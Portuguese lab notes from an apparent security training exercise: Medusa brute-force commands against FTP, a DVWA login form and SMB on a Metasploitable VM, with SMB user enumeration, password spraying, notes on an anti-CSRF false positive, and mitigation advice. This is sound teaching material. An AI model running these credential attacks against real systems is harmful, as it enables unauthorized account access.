# Comandos utilizados no laboratório

Ambiente: Kali Linux (atacante) e Metasploitable 2 (alvo), ambos na mesma
rede host-only do VirtualBox (ex.: `vboxnet0`, faixa `192.168.56.0/24`).

## 1. Descobrir o IP da Metasploitable

Dentro da Metasploitable:
```bash
ifconfig
```

Do lado do Kali, para confirmar que ela responde:
```bash
ping -c 3 192.168.56.101
```

## 2. Força bruta em FTP com Medusa

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/pass.txt -M ftp
```

- `-h` endereço do alvo
- `-U` wordlist de usuários
- `-P` wordlist de senhas
- `-M` módulo (protocolo) a atacar

## 3. Força bruta no formulário web (DVWA) com Medusa

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

**Limitação encontrada:** o DVWA usa um token anti-CSRF que muda a cada
carregamento da página. O Medusa, em linha de comando simples, não consegue
capturar esse token, então ele pode marcar como "sucesso" tentativas que na
verdade falharam (falso positivo), porque a resposta do servidor não contém
literalmente a frase configurada em `FAIL=`.

### Solução: script Python com tratamento do token

Veja `scripts/dvwa_bruteforce.py`, que carrega a página antes de cada
tentativa, extrai o token `user_token` atual e só então envia o login.

```bash
pip install requests beautifulsoup4
python3 scripts/dvwa_bruteforce.py
```

## 4. Enumeração de usuários e password spraying em SMB

Enumerar usuários do Samba na Metasploitable:
```bash
smbclient -L 192.168.56.101 -N
enum4linux -U 192.168.56.101
```

Password spraying (testar poucas senhas comuns contra vários usuários, para
evitar bloqueio de conta):
```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -p "msfadmin" -M smbnt
```

## 5. Validação de acesso

Após encontrar uma credencial válida, validar manualmente:
```bash
ftp 192.168.56.101
# ou
smbclient //192.168.56.101/tmp -U msfadmin
```

## Recomendações de mitigação

- Trocar senhas padrão (`msfadmin`, `admin`, `password`) por senhas fortes.
- Limitar tentativas de login (bloqueio de conta após N tentativas).
- Usar autenticação multifator sempre que possível.
- Em aplicações web, manter o token anti-CSRF e também implementar
  rate-limiting por IP.
- Monitorar logs de autenticação para identificar tentativas de força bruta.
